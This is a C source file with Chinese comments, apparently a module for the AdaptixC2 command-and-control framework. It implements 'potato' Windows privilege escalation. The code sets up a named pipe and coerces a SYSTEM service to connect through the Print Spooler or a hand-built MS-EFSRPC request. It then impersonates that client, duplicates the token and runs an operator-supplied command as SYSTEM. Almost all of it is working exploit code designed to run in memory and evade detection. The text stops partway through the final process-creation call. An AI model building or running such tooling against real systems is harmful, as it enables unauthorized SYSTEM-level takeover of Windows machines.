// ============================================================================
//  potato_tail.c — 土豆家族（GodPotato/SweetPotato/JuicyPotato/PrintSpoofer…）
//  的「公共尾段」BOF 化骨架，用于 AdaptixC2 beacon 的 `execute bof`（纯内存）
// ============================================================================
//  为什么要这么拆：
//    所有土豆变体的差别只有「触发端」(trigger) —— 让某个高权限服务去连你的
//    命名管道。触发之后的部分是同一个：ImpersonateNamedPipeClient →
//    DuplicateTokenEx(SecurityImpersonation→TokenPrimary) →
//    CreateProcessWithTokenW / BeaconUseToken。
//    所以维护 1 份尾段 + N 个 trigger 函数，而不是 N 个 exe。
//
//  参数（由 axs 用 ax.bof_pack 打包，与 Extension-Kit 的 DCOMPotato 同格式）：
//    int    mode     0=自检(同用户)  1=spooler 触发  2=只做尾段(由外部触发)
//    wstr   cmd      触发成功后要执行的命令行（mode=0 时可空）
//
//  编译（产出 COFF，不是 PE，目标机零落地）：
//    x86_64-w64-mingw32-gcc -c -Os -fno-builtin -fno-stack-protector \
//        -fno-asynchronous-unwind-tables -fno-ident -o potato_tail.x64.o potato_tail.c
//    i686-w64-mingw32-gcc   -c -Os -fno-builtin -fno-stack-protector \
//        -fno-asynchronous-unwind-tables -fno-ident -o potato_tail.x86.o potato_tail.c
//
//  用法（axs）：execute bof "<...>/potato_tail.x64.o" <bof_pack 结果>
// ============================================================================

#include <windows.h>
#include <winspool.h>

// ---- 最小 beacon.h（符号名由 COFF 加载器按 __imp_ 前缀 + djb2 哈希解析）----
typedef struct {
    char* original;
    char* buffer;
    int   size;
    int   length;
} datap;

DECLSPEC_IMPORT void  BeaconDataParse(datap* parser, char* buffer, int size);
DECLSPEC_IMPORT int   BeaconDataInt(datap* parser);
DECLSPEC_IMPORT char* BeaconDataExtract(datap* parser, int* size);
DECLSPEC_IMPORT void  BeaconPrintf(int type, const char* fmt, ...);
DECLSPEC_IMPORT BOOL  BeaconIsAdmin();
DECLSPEC_IMPORT BOOL  BeaconUseToken(HANDLE token);

#define CALLBACK_OUTPUT 0x0
#define CALLBACK_ERROR  0x0d

// ---- 动态解析的 Win32（BOF 惯例：DLL$Func，加载器用 LoadLibraryA + 哈希找符号）----
DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$CreateNamedPipeA(LPCSTR, DWORD, DWORD, DWORD, DWORD, DWORD, DWORD, LPSECURITY_ATTRIBUTES);
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$ConnectNamedPipe(HANDLE, LPOVERLAPPED);
DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$CreateEventA(LPSECURITY_ATTRIBUTES, BOOL, BOOL, LPCSTR);
/* 这两个在现代 Windows 的 kernel32 里没有按名导出（只在 kernelbase 里），
   主仓库 bof_loader 已加跨模块兜底（kernelbase/kernel32/advapi32/ntdll），
   所以这里照 CS BOF 的习惯写 KERNEL32$ 就行。 */
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$ImpersonateNamedPipeClient(HANDLE);
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$RevertToSelf(void);

DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$CreateFileA(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$WriteFile(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$ReadFile(HANDLE, LPVOID, DWORD, LPDWORD, LPOVERLAPPED);
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$CloseHandle(HANDLE);
DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$GetCurrentProcess(void);
DECLSPEC_IMPORT DWORD  WINAPI KERNEL32$GetLastError(void);
DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$CreateThread(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
DECLSPEC_IMPORT DWORD  WINAPI KERNEL32$WaitForSingleObject(HANDLE, DWORD);
DECLSPEC_IMPORT DWORD  WINAPI KERNEL32$GetCurrentProcessId(void);
DECLSPEC_IMPORT void   WINAPI KERNEL32$Sleep(DWORD);
DECLSPEC_IMPORT HMODULE WINAPI KERNEL32$LoadLibraryA(LPCSTR);
DECLSPEC_IMPORT FARPROC WINAPI KERNEL32$GetProcAddress(HMODULE, LPCSTR);

DECLSPEC_IMPORT BOOL   WINAPI ADVAPI32$OpenProcessToken(HANDLE, DWORD, PHANDLE);
DECLSPEC_IMPORT BOOL   WINAPI ADVAPI32$DuplicateTokenEx(HANDLE, DWORD, LPSECURITY_ATTRIBUTES, SECURITY_IMPERSONATION_LEVEL, TOKEN_TYPE, PHANDLE);
DECLSPEC_IMPORT BOOL   WINAPI ADVAPI32$GetTokenInformation(HANDLE, TOKEN_INFORMATION_CLASS, LPVOID, DWORD, LPDWORD);
DECLSPEC_IMPORT BOOL   WINAPI ADVAPI32$LookupPrivilegeValueA(LPCSTR, LPCSTR, PLUID);

DECLSPEC_IMPORT BOOL   WINAPI ADVAPI32$CreateProcessWithTokenW(HANDLE, DWORD, LPCWSTR, LPWSTR, DWORD, LPVOID, LPCWSTR, LPSTARTUPINFOW, LPPROCESS_INFORMATION);

// spooler 触发（PrintSpoofer 路线）：让 spoolsv 主动连我们的管道
/* winspool.drv 模块名带扩展名，无法写成 C 标识符：运行时用 LoadLibraryA + GetProcAddress 解析 */

// ---------------------------------------------------------------------------
//  尾段：拿到 impersonation token 之后提权
// ---------------------------------------------------------------------------
static HANDLE g_pipe = INVALID_HANDLE_VALUE;
static char   g_pipeName[MAX_PATH];
static wchar_t g_pipeNameW[MAX_PATH];

static BOOL BuildPipeName(void)
{
    DWORD pid = KERNEL32$GetCurrentProcessId();
    const char* hex = "0123456789abcdef";
    const char* pre = "\\\\.\\pipe\\";
    char* out = g_pipeName;
    unsigned int v[2];
    v[0] = pid;
    v[1] = (unsigned int)(ULONG_PTR)&g_pipe;

    while (*pre) *out++ = *pre++;
    for (int n = 0; n < 2; n++) {
        for (int s = 28; s >= 0; s -= 4)
            *out++ = hex[(v[n] >> s) & 0xF];
    }
    *out = 0;
    // 宽字符版本（spooler 触发必须是 UNICODE 路径）
    int i = 0;
    for (; g_pipeName[i] && i < MAX_PATH - 1; i++)
        g_pipeNameW[i] = (wchar_t)g_pipeName[i];
    g_pipeNameW[i] = 0;
    return TRUE;
}

// ---- 最小 DCE/RPC 客户端（mode 2：MS-EFSRPC，EfsPotato / SharpEfsPotato 路线）----
// 不走 rpcrt4 的 RPC 运行时（BOF 里加载 rpcrt4 会带来一串 CRT 依赖），
// 直接在命名管道上按 DCE/RPC 5.0 手写 bind + request 两个 PDU。
// 接口：efsrpc  c681d488-d850-11d0-8c52-00c04fd90f7e v1.0
// 方法：opnum 0 = EfsRpcOpenFileRaw(handle, FileName, Flags)
// 语义：lsass 以 SYSTEM 身份解析 FileName → 主动连 \\127.0.0.1\pipe\<我们的管道>
//       → 我们 ImpersonateNamedPipeClient 就拿到 SYSTEM 令牌。
static void Put16(BYTE* p, unsigned short v) { p[0] = (BYTE)v; p[1] = (BYTE)(v >> 8); }
static void Put32(BYTE* p, unsigned int v)
{ p[0] = (BYTE)v; p[1] = (BYTE)(v >> 8); p[2] = (BYTE)(v >> 16); p[3] = (BYTE)(v >> 24); }

static void RpcHdr(BYTE* b, BYTE ptype, unsigned int fragLen, unsigned int callId)
{
    b[0] = 5; b[1] = 0; b[2] = ptype; b[3] = 0x03;   /* ver, minor, ptype, FIRST|LAST frag */
    b[4] = 0x10; b[5] = 0; b[6] = 0; b[7] = 0;       /* drep: little-endian, ASCII, IEEE */
    Put16(b + 8, (unsigned short)fragLen);
    Put16(b + 10, 0);                                 /* auth_len */
    Put32(b + 12, callId);
}

/* 接口/方法（MS-EFSR 3.1.4.2）：
     \pipe\lsarpc -> 接口 c681d488-d850-11d0-8c52-00c04fd90f7e v1.0
     \pipe\efsrpc -> 接口 df1941c5-fe89-4e79-bf10-463657acf44d v1.0   ← 两条管道的 IID 不同
     opnum 0 = EfsRpcOpenFileRaw, 1 = EfsRpcReadFileRaw, 2 = EfsRpcWriteFileRaw,
     3 = EfsRpcCloseRaw, 4 = EfsRpcEncryptFileSrv, 5 = EfsRpcDecryptFileSrv

   实测进度（Win10 22631，2026-12-15）：
     - bind 必须带 p_cont_list_t 的 reserved2（2 字节），否则 BIND_NACK(13)
     - IID 按管道分（lsarpc:c681d488… / efsrpc:df1941c5…）
     - 只提议 NDR32(v2.0) 时 bind_ack 回 result=2 reason=2
       （provider_rejection / proposed transfer syntaxes not supported）
       → 这里同时列 NDR32+NDR64，并按 bind_ack 里回显的被接受传输语法选编码 */
static void Put64(BYTE* p, unsigned long long v)
{
    Put32(p, (unsigned int)(v & 0xFFFFFFFFu));
    Put32(p + 4, (unsigned int)(v >> 32));
}

/* 取 OS build：RtlGetVersion 不受 EXE manifest 的兼容性声明影响。
   Win10 最高 19045；22000=Win11 21H2 / 22621=22H2 / 22631=23H2。
   MS-EFSR 附录 B<36>: Windows 11 22H2 起 \pipe\lsarpc 不再提供 EFSRPC 端点。 */
static DWORD OsBuildNumber(void)
{
    typedef long (WINAPI *pfnRtlGetVersion)(OSVERSIONINFOW*);
    HMODULE hNtdll = KERNEL32$LoadLibraryA("ntdll.dll");
    if (!hNtdll) return 0;
    pfnRtlGetVersion p = (pfnRtlGetVersion)KERNEL32$GetProcAddress(hNtdll, "RtlGetVersion");
    if (!p) return 0;
    OSVERSIONINFOW v;
    BYTE* pv = (BYTE*)&v;
    for (unsigned k = 0; k < sizeof(v); k++) pv[k] = 0;
    v.dwOSVersionInfoSize = sizeof(v);
    if (p(&v) != 0) return 0;
    return v.dwBuildNumber;
}

static BOOL TriggerEfs(void)
{
    static const BYTE kIidLsa[16] = {   /* c681d488-d850-11d0-8c52-00c04fd90f7e */
        0x88,0xD4,0x81,0xC6, 0x50,0xD8, 0xD0,0x11, 0x8C,0x52,0x00,0xC0,0x4F,0xD9,0x0F,0x7E };
    static const BYTE kIidPipe[16] = {  /* df1941c5-fe89-4e79-bf10-463657acf44d */
        0xC5,0x41,0x19,0xDF, 0x89,0xFE, 0x79,0x4E, 0xBF,0x10,0x46,0x36,0x57,0xAC,0xF4,0x4D };
    static const BYTE kNdr32[16] = {    /* 8a885d04-1ceb-11c9-9fe8-00c04fd9122f */
        0x04,0x5D,0x88,0x8A, 0xEB,0x1C, 0xC9,0x11, 0x9F,0xE8,0x00,0xC0,0x4F,0xD9,0x12,0x2F };
    static const BYTE kNdr64[16] = {    /* 71710533-beba-4937-8319-b5dbef9ccc36 */
        0x33,0x05,0x71,0x71, 0xBA,0xBE, 0x37,0x49, 0x83,0x19,0xB5,0xDB,0xEF,0x9C,0xCC,0x36 };
    static const char* kPipes[2] = { "\\\\.\\pipe\\lsarpc", "\\\\.\\pipe\\efsrpc" };

    /* 目标：\\127.0.0.1\pipe\<我们的管道名>（g_pipeName 形如 \\.\pipe\<hex>） */
    char unc[260];
    {
        const char* p = g_pipeName;
        if (p[0] == '\\' && p[1] == '\\' && p[2] == '.' && p[3] == '\\' && p[4] == 'p')
            p += 9;                       /* 跳过 \\.\pipe */
        else
            p = g_pipeName;
        const char* pre = "\\\\127.0.0.1\\pipe\\";
        int i = 0;
        while (pre[i]) { unc[i] = pre[i]; i++; }
        int j = 0;
        while (p[j] && i < (int)sizeof(unc) - 2) { unc[i++] = p[j++]; }
        unc[i] = 0;
    }
    int uncChars = 0;
    while (unc[uncChars]) uncChars++;

    int sent = 0;

    DWORD build = OsBuildNumber();
    BeaconPrintf(CALLBACK_OUTPUT, "efs: os build=%lu\n", (unsigned long)build);
    int skipLsa = (build >= 22621) ? 1 : 0;   /* Win11 22H2+ 没有 lsarpc EFSRPC 端点 */
    if (skipLsa)
        BeaconPrintf(CALLBACK_OUTPUT, "efs: build %lu >= 22621 -> skip \\\\.\\pipe\\lsarpc (endpoint removed)\n", (unsigned long)build);
    for (int pi = 0; pi < 2; pi++) {
        if (pi == 0 && skipLsa) continue;
        const BYTE* iid = (pi == 0) ? kIidLsa : kIidPipe;

        /* syntaxMode: 0=只 NDR32，1=只 NDR64，2=NDR32+NDR64（NDR32 在前） */
        for (int smi = 0; smi < 3; smi++) {
            int sm = (smi == 0) ? 2 : ((smi == 1) ? 1 : 0);
            int pipeUsable = 1;
            for (int attempt = 0; attempt < 6; attempt++) {
                if (!pipeUsable)
                    break;

                int kind = attempt % 3;            /* 0=opnum0+Flags0  1=opnum0+Flags1  2=opnum4 */
                unsigned short opnum = (kind == 2) ? 4 : 0;
                int flagsVal = (kind == 1) ? 1 : 0;
                const char* fpath = (attempt < 3) ? unc : g_pipeName;
                int fchars = 0; while (fpath[fchars]) fchars++;
                HANDLE h = KERNEL32$CreateFileA(kPipes[pi], GENERIC_READ | GENERIC_WRITE, 0, NULL,
                                                OPEN_EXISTING, 0, NULL);
                if (h == INVALID_HANDLE_VALUE) {
                    BeaconPrintf(CALLBACK_OUTPUT, "efs: open %s failed (%lu)\n", kPipes[pi], KERNEL32$GetLastError());
                    pipeUsable = 0;
                    break;
                }
                DWORD wrote = 0, read = 0;
                BYTE resp[1024];

                /* ---- BIND ---- */
                BYTE bind[160];
                int i = 16;
                Put16(bind + i, 4280); i += 2;          /* max_xmit_frag */
                Put16(bind + i, 4280); i += 2;          /* max_recv_frag */
                Put32(bind + i, 0);    i += 4;          /* assoc_group */
                bind[i++] = 1; bind[i++] = 0;           /* n_ctx_items, reserved */
                Put16(bind + i, 0);    i += 2;          /* reserved2（p_cont_list_t） */
                Put16(bind + i, 0);    i += 2;          /* p_cont_id */
                bind[i++] = (sm == 2) ? 2 : 1;          /* n_transfer_syn */
                bind[i++] = 0;                          /* reserved */
                for (int k = 0; k < 16; k++) bind[i++] = iid[k];
                Put16(bind + i, 1); i += 2; Put16(bind + i, 0); i += 2;   /* if_ver 1.0 */
                if (sm != 1) {                          /* NDR32 */
                    for (int k = 0; k < 16; k++) bind[i++] = kNdr32[k];
                    Put16(bind + i, 2); i += 2; Put16(bind + i, 0); i += 2;   /* NDR 2.0 */
                }
                if (sm != 0) {                          /* NDR64 */
                    for (int k = 0; k < 16; k++) bind[i++] = kNdr64[k];
                    Put16(bind + i, 1); i += 2; Put16(bind + i, 0); i += 2;   /* NDR64 1.0 */
                }
                RpcHdr(bind, 11 /*BIND*/, (unsigned int)i, 1);

                if (!KERNEL32$WriteFile(h, bind, (DWORD)i, &wrote, NULL) || wrote != (DWORD)i ||
                    !KERNEL32$ReadFile(h, resp, sizeof(resp), &read, NULL) || read < 16) {
                    BeaconPrintf(CALLBACK_OUTPUT, "efs: %s sm=%d bind io failed (%lu)\n",
                                 kPipes[pi], sm, KERNEL32$GetLastError());
                    KERNEL32$CloseHandle(h);
                    pipeUsable = 0;
                    break;
                }
                if (resp[2] != 12) {
                    BeaconPrintf(CALLBACK_OUTPUT, "efs: %s sm=%d bind rejected (ptype=%u len=%lu) hex:",
                                 kPipes[pi], sm, (unsigned)resp[2], read);
                    ULONG dn = read < 24 ? read : 24;
                    for (ULONG k = 0; k < dn; k++)
                        BeaconPrintf(CALLBACK_OUTPUT, " %02x", (unsigned)resp[k]);
                    BeaconPrintf(CALLBACK_OUTPUT, "\n");
                    KERNEL32$CloseHandle(h);
                    break;                              /* 换下一组传输语法 */
                }

                /* BIND_ACK 的 per-context 结果 + 被接受的传输语法 */
                int rejected = 0, useNdr64 = 0;
                {
                    ULONG off = 24;                      /* 16 hdr + 2+2+4 */
                    if (read >= 26) {
                        ULONG secLen = (ULONG)resp[24] | ((ULONG)resp[25] << 8);
                        off = 26 + secLen;
                        off = (off + 3) & ~3UL;          /* sec_addr 后 4 字节对齐 */
                    }
                    if (off + 12 <= read) {
                        unsigned char  nres   = resp[off];
                        unsigned short result = (unsigned short)(resp[off + 4] | (resp[off + 5] << 8));
                        unsigned short reason = (unsigned short)(resp[off + 6] | (resp[off + 7] << 8));
                        int is64 = 0;
                        if (off + 8 + 16 <= read) {
                            is64 = 1;
                            for (int k = 0; k < 16; k++)
                                if (resp[off + 8 + k] != kNdr64[k]) { is64 = 0; break; }
                        }
                        BeaconPrintf(CALLBACK_OUTPUT,
                                     "efs: %s sm=%d bind ack n_results=%u result=%u reason=%u syntax=%s\n",
                                     kPipes[pi], sm, (unsigned)nres, (unsigned)result,
                                     (unsigned)reason, is64 ? "NDR64" : "NDR32");
                        if (nres == 0 || result != 0)
                            rejected = 1;
                        else
                            useNdr64 = is64;
                    }
                }
                if (rejected) {
                    KERNEL32$CloseHandle(h);
                    break;                              /* 换下一组传输语法 */
                }

                /* ---- REQUEST ---- */
                BYTE req[700];
                int q = 16;
                int stubStart = 24;                      /* 16 hdr + alloc_hint(4) + ctx(2) + opnum(2) */
                int s = stubStart;
                if (!useNdr64) {
                    /* NDR32：4 字节指针/计数 */
                    if (opnum == 0) { Put32(req + s, 0x00020000); s += 4; }   /* [out] hContext 指针 */
                    Put32(req + s, 0x00020000); s += 4;      /* FileName 指针 */
                    Put32(req + s, (unsigned int)(fchars + 1)); s += 4;   /* max_count */
                    Put32(req + s, 0); s += 4;                              /* offset */
                    Put32(req + s, (unsigned int)fchars); s += 4;         /* actual_count */
                    for (int k = 0; k < fchars; k++) { req[s++] = (BYTE)fpath[k]; req[s++] = 0; }
                    req[s++] = 0; req[s++] = 0;
                    while ((s - stubStart) & 3) req[s++] = 0;
                    if (opnum == 0) { Put32(req + s, (unsigned int)flagsVal); s += 4; }   /* Flags */
                } else {
                    /* NDR64：8 字节指针，一致性数组的头也是 8 字节 */
                    if (opnum == 0) { Put64(req + s, 0x20000ull); s += 8; }   /* [out] hContext */
                    Put64(req + s, 0x20000ull); s += 8;      /* FileName 指针 */
                    Put64(req + s, (unsigned long long)(fchars + 1)); s += 8;
                    Put64(req + s, 0); s += 8;
                    Put64(req + s, (unsigned long long)fchars); s += 8;
                    for (int k = 0; k < fchars; k++) { req[s++] = (BYTE)fpath[k]; req[s++] = 0; }
                    req[s++] = 0; req[s++] = 0;
                    while ((s - stubStart) & 7) req[s++] = 0;
                    if (opnum == 0) { Put32(req + s, (unsigned int)flagsVal); s += 4; }   /* Flags */
                }

                int stubLen = s - stubStart;
                Put32(req + q, (unsigned int)stubLen); q += 4;
                Put16(req + q, 0); q += 2;
                Put16(req + q, opnum); q += 2;
                RpcHdr(req, 0 /*REQUEST*/, (unsigned int)s, (unsigned int)(2 + attempt));

                if (!KERNEL32$WriteFile(h, req, (DWORD)s, &wrote, NULL) || wrote != (DWORD)s) {
                    BeaconPrintf(CALLBACK_OUTPUT, "efs: %s opnum=%u write failed (%lu)\n",
                                 kPipes[pi], (unsigned)opnum, KERNEL32$GetLastError());
                    KERNEL32$CloseHandle(h);
                    continue;
                }
                sent = 1;

                unsigned int status = 0;
                DWORD r = 0;
                if (KERNEL32$ReadFile(h, resp, sizeof(resp), &r, NULL) && r >= 24) {
                    unsigned ptype = (unsigned)resp[2];
                    if (ptype == 2 /*RESPONSE*/ && r >= 28) {
                        status = (unsigned int)resp[r - 4] | ((unsigned int)resp[r - 3] << 8)
                               | ((unsigned int)resp[r - 2] << 16) | ((unsigned int)resp[r - 1] << 24);
                    } else if (ptype == 3 /*FAULT*/ && r >= 28) {
                        status = (unsigned int)resp[24] | ((unsigned int)resp[25] << 8)
                               | ((unsigned int)resp[26] << 16) | ((unsigned int)resp[27] << 24);
                    }
                    BeaconPrintf(CALLBACK_OUTPUT,
                                 "efs: %s sm=%d enc=%s opnum=%u kind=%d path=%s ptype=%u status=0x%08x\n",
                                 kPipes[pi], sm, useNdr64 ? "NDR64" : "NDR32",
                                 (unsigned)opnum, kind, (attempt < 3) ? "unc" : "dev", ptype, status);
                } else {
                    BeaconPrintf(CALLBACK_OUTPUT, "efs: %s sm=%d opnum=%u attempt=%d sent (no response)\n",
                                 kPipes[pi], sm, (unsigned)opnum, attempt);
                }
                KERNEL32$CloseHandle(h);

                if (status == 0)
                    return TRUE;
            }
            if (!pipeUsable)
                break;                      /* 管道打不开：不用再试别的传输语法 */
        }
    }

    if (sent) {
        BeaconPrintf(CALLBACK_OUTPUT, "efs: request sent (non-zero status; waiting for callback anyway)\n");
        return TRUE;
    }
    BeaconPrintf(CALLBACK_ERROR, "efs: no RPC call could be sent (lsarpc / efsrpc)\n");
    return FALSE;
}

// 触发端：把高权限连接送到管道上。返回 TRUE 表示已有人连上来。
static BOOL TriggerSeImpersonate(int mode)
{
    if (mode == 0) {
        // 自检：本进程用当前身份连一次，只为验证 尾段 逻辑跑得通
        // 注意：CreateFile 不指定 SQOS 时默认是 SecurityAnonymous，服务端
        // ImpersonateNamedPipeClient 会拿 ERROR_CANNOT_IMPERSONATE (1368)。
        // 自检必须带上 SECURITY_SQOS_PRESENT | SECURITY_IMPERSONATION（实测踩过）。
        HANDLE h = KERNEL32$CreateFileA(g_pipeName, GENERIC_READ | GENERIC_WRITE, 0, NULL,
                                        OPEN_EXISTING,
                                        SECURITY_SQOS_PRESENT | SECURITY_IMPERSONATION, NULL);
        if (h == INVALID_HANDLE_VALUE) {
            BeaconPrintf(CALLBACK_ERROR, "selftest: client connect failed (%lu)\n", KERNEL32$GetLastError());
            return FALSE;
        }
        DWORD w = 0;
        KERNEL32$WriteFile(h, "x", 1, &w, NULL);
        KERNEL32$CloseHandle(h);
        return TRUE;
    }

    if (mode == 1) {
        // PrintSpoofer 路线：spoolsv 会以 SYSTEM 连回来（要求 Spooler 服务在跑）
        HMODULE hSpool = KERNEL32$LoadLibraryA("winspool.drv");
        if (!hSpool) {
            BeaconPrintf(CALLBACK_ERROR, "spooler: winspool.drv load failed\n");
            return FALSE;
        }
        typedef BOOL (WINAPI *pOpenPrinterA)(LPSTR, LPHANDLE, LPPRINTER_DEFAULTSA);
        typedef DWORD (WINAPI *pRpcRemote)(HANDLE, DWORD, DWORD, LPWSTR, DWORD, LPWSTR);
        pOpenPrinterA pOpen = (pOpenPrinterA)KERNEL32$GetProcAddress(hSpool, "OpenPrinterA");
        pRpcRemote   pRpc  = (pRpcRemote)KERNEL32$GetProcAddress(hSpool, "RpcRemoteFindFirstPrinterChangeNotificationEx");
        /* RpcRemoteFindFirstPrinterChangeNotificationEx 在多数系统上由 spoolss.dll 导出，
           winspool.drv 里没有（实测 "spooler: exports not found"）。两个都找一遍。 */
        if (!pRpc) {
            HMODULE hSpoolss = KERNEL32$LoadLibraryA("spoolss.dll");
            if (hSpoolss)
                pRpc = (pRpcRemote)KERNEL32$GetProcAddress(hSpoolss, "RpcRemoteFindFirstPrinterChangeNotificationEx");
        }
        if (!pRpc) {
            HMODULE hSpoolss2 = KERNEL32$LoadLibraryA("spoolss.dll");
            BeaconPrintf(CALLBACK_OUTPUT, "spooler: RpcRemoteFindFirstPrinterChangeNotificationEx not found (winspool.drv, spoolss.dll=%p)\n", (void*)hSpoolss2);
        }
        if (!pOpen || !pRpc) {
            BeaconPrintf(CALLBACK_ERROR, "spooler: exports not found\n");
            return FALSE;
        }
        HANDLE hPrinter = NULL;
        if (!pOpen("\\\\127.0.0.1", &hPrinter, NULL) || hPrinter == NULL) {
            BeaconPrintf(CALLBACK_ERROR, "spooler: OpenPrinter failed, service down? (%lu)\n", KERNEL32$GetLastError());
            return FALSE;
        }
        pRpc(hPrinter, 0 /*PRINTER_CHANGE_ADD_JOB*/, 0, g_pipeNameW, 0, NULL);
        KERNEL32$CloseHandle(hPrinter);
        return TRUE;   // 是否真的连上来，由 ConnectNamedPipe 的结果决定
    }

    if (mode == 2) {
        // EFS-RPC 触发（EfsPotato / SharpEfsPotato 路线）：lsass 以 SYSTEM 身份解析
        // \\127.0.0.1\pipe\<管道> → 主动连上我们的管道。
        return TriggerEfs();
    }

    if (mode == 4) {
        // 保留给后续变体（DCOM / RpcSs / WinRM）：同一接口，换 trigger 函数即可。
        BeaconPrintf(CALLBACK_ERROR,
                     "mode 4: DCOM/RpcSs/WinRM trigger not ported yet (see bof/triggers/README.md)\n");
        return FALSE;
    }

    if (mode == 3) {
        // 外部触发：管道已建好，直接等对端连入。
        // 用法：先跑本 BOF（异步 -a），再用另一个 trigger BOF / 进程去连 g_pipeName。
        BeaconPrintf(CALLBACK_OUTPUT, "mode 3: waiting for external trigger on %s\n", g_pipeName);
        return TRUE;
    }

    BeaconPrintf(CALLBACK_ERROR, "unknown mode %d\n", mode);
    return FALSE;
}

static DWORD WINAPI SelfTestThread(LPVOID param)
{
    KERNEL32$Sleep(150);
    /* mode 0 走的就是这个线程（go() 里 CreateThread(SelfTestThread)），不是
       TriggerSeImpersonate(0)；两处都得带 SQOS，否则 CreateFile 默认
       SecurityAnonymous → 服务端 ImpersonateNamedPipeClient 拿 1368。 */
    HANDLE h = KERNEL32$CreateFileA(g_pipeName, GENERIC_READ | GENERIC_WRITE, 0, NULL,
                                    OPEN_EXISTING,
                                    SECURITY_SQOS_PRESENT | SECURITY_IMPERSONATION, NULL);
    if (h != INVALID_HANDLE_VALUE) {
        DWORD w = 0;
        KERNEL32$WriteFile(h, "x", 1, &w, NULL);
        /* 等对端（服务端）模拟完并关闭，再断开；立刻 Close 会让
           ImpersonateNamedPipeClient 拿不到有效客户端信息 */
        KERNEL32$Sleep(500);
        KERNEL32$CloseHandle(h);
    }
    return 0;
}

void go(char* args, int len)
{
    datap parser;
    BeaconDataParse(&parser, args, len);

    int   mode = BeaconDataInt(&parser);
    int   cmdLen = 0;
    char* cmdW = BeaconDataExtract(&parser, &cmdLen);   // UTF-16 命令行
    wchar_t* cmd = (wchar_t*)cmdW;

    BeaconPrintf(CALLBACK_OUTPUT, "potato_tail: mode=%d admin=%d build=%s\n", mode, BeaconIsAdmin(), "os-compat");

    BuildPipeName();
    BeaconPrintf(CALLBACK_OUTPUT, "pipe: %s\n", g_pipeName);

    g_pipe = KERNEL32$CreateNamedPipeA(
        g_pipeName,
        PIPE_ACCESS_DUPLEX | FILE_FLAG_OVERLAPPED,
        /* mode 2 的 EFS 触发是走 \\\\127.0.0.1\pipe\... 的 SMB 环回 —— 对管道来说是*远程*客户端，
           PIPE_REJECT_REMOTE_CLIENTS 会把 lsass 的连接直接拒掉 → 服务端 0x5 ACCESS_DENIED、
           我们这边永远等不到连接（实测 19:00:28 那次就是这样）。所以 mode 2 不能带这个标志。 */
        PIPE_TYPE_BYTE | PIPE_WAIT | ((mode == 2) ? 0 : PIPE_REJECT_REMOTE_CLIENTS),
        1, 0x1000, 0x1000, 0, NULL);
    if (g_pipe == INVALID_HANDLE_VALUE) {
        BeaconPrintf(CALLBACK_ERROR, "CreateNamedPipeA failed (%lu)\n", KERNEL32$GetLastError());
        return;
    }

    HANDLE hSelfThread = NULL;
    if (mode == 0)
        hSelfThread = KERNEL32$CreateThread(NULL, 0, SelfTestThread, NULL, 0, NULL);
    else if (!TriggerSeImpersonate(mode)) {
        BeaconPrintf(CALLBACK_ERROR, "trigger failed\n");
        KERNEL32$CloseHandle(g_pipe);
        return;
    }

    /* 等触发端连上来 —— 必须有超时：
       ConnectNamedPipe 是阻塞的，触发没成功（比如 EFS-RPC 被补丁拒了）就会永远卡在
       这里，BOF 的输出要等 go() 返回才回传 → 客户端表现为"打完没回显、任务卡住"。
       改成 overlapped + WaitForSingleObject(WAIT_TIMEOUT) 后一定会返回并打印诊断。 */
    HANDLE hEv = KERNEL32$CreateEventA(NULL, TRUE, FALSE, NULL);
    OVERLAPPED ov;
    {
        BYTE* pv = (BYTE*)&ov;
        for (unsigned k = 0; k < sizeof(OVERLAPPED); k++) pv[k] = 0;
    }
    ov.hEvent = hEv;
    BOOL connOk = KERNEL32$ConnectNamedPipe(g_pipe, &ov);
    DWORD connErr = connOk ? 0 : KERNEL32$GetLastError();
    if (!connOk && connErr == ERROR_IO_PENDING) {
        DWORD wr = KERNEL32$WaitForSingleObject(hEv, 6000);
        if (wr == WAIT_TIMEOUT) {
            BeaconPrintf(CALLBACK_ERROR,
                         "no trigger connection within 6s (trigger sent but nobody connected)\n");
            KERNEL32$CloseHandle(g_pipe);
            if (hEv) KERNEL32$CloseHandle(hEv);
            return;
        }
        if (wr != WAIT_OBJECT_0) {
            BeaconPrintf(CALLBACK_ERROR, "wait for pipe connect failed (wait=%lu)\n", wr);
            KERNEL32$CloseHandle(g_pipe);
            if (hEv) KERNEL32$CloseHandle(hEv);
            return;
        }
    } else if (!connOk && connErr != ERROR_PIPE_CONNECTED && connErr != ERROR_NO_DATA) {
        BeaconPrintf(CALLBACK_ERROR, "ConnectNamedPipe failed (%lu)\n", connErr);
        KERNEL32$CloseHandle(g_pipe);
        if (hEv) KERNEL32$CloseHandle(hEv);
        return;
    }
    if (hEv) KERNEL32$CloseHandle(hEv);

    if (!KERNEL32$ImpersonateNamedPipeClient(g_pipe)) {
        BeaconPrintf(CALLBACK_ERROR, "ImpersonateNamedPipeClient failed (%lu)\n", KERNEL32$GetLastError());
        KERNEL32$CloseHandle(g_pipe);
        return;
    }

    // 当前线程现在带着 pipe 客户端的身份（理想情况下是 SYSTEM）
    HANDLE hImp = NULL, hPrim = NULL;
    BOOL ok = FALSE;

    if (ADVAPI32$OpenProcessToken(KERNEL32$GetCurrentProcess(), TOKEN_DUPLICATE | TOKEN_QUERY, &hImp)) {
        if (ADVAPI32$DuplicateTokenEx(hImp, MAXIMUM_ALLOWED, NULL,
                                      SecurityImpersonation, TokenPrimary, &hPrim)) {
            if (cmd && cmdLen > 2 && cmd[0]) {   /* 空 wstr 时 cmd 可能指向垃圾，必须看长度 */
                STARTUPINFOW si = { 0 };
                PROCESS_INFORMATION pi = { 0 };
                si.cb = sizeof(si);
                ok = ADVAPI32$CreateProcessWithTokenW(hPrim, 0 /*LOGON_WITH_PROFILE*/,
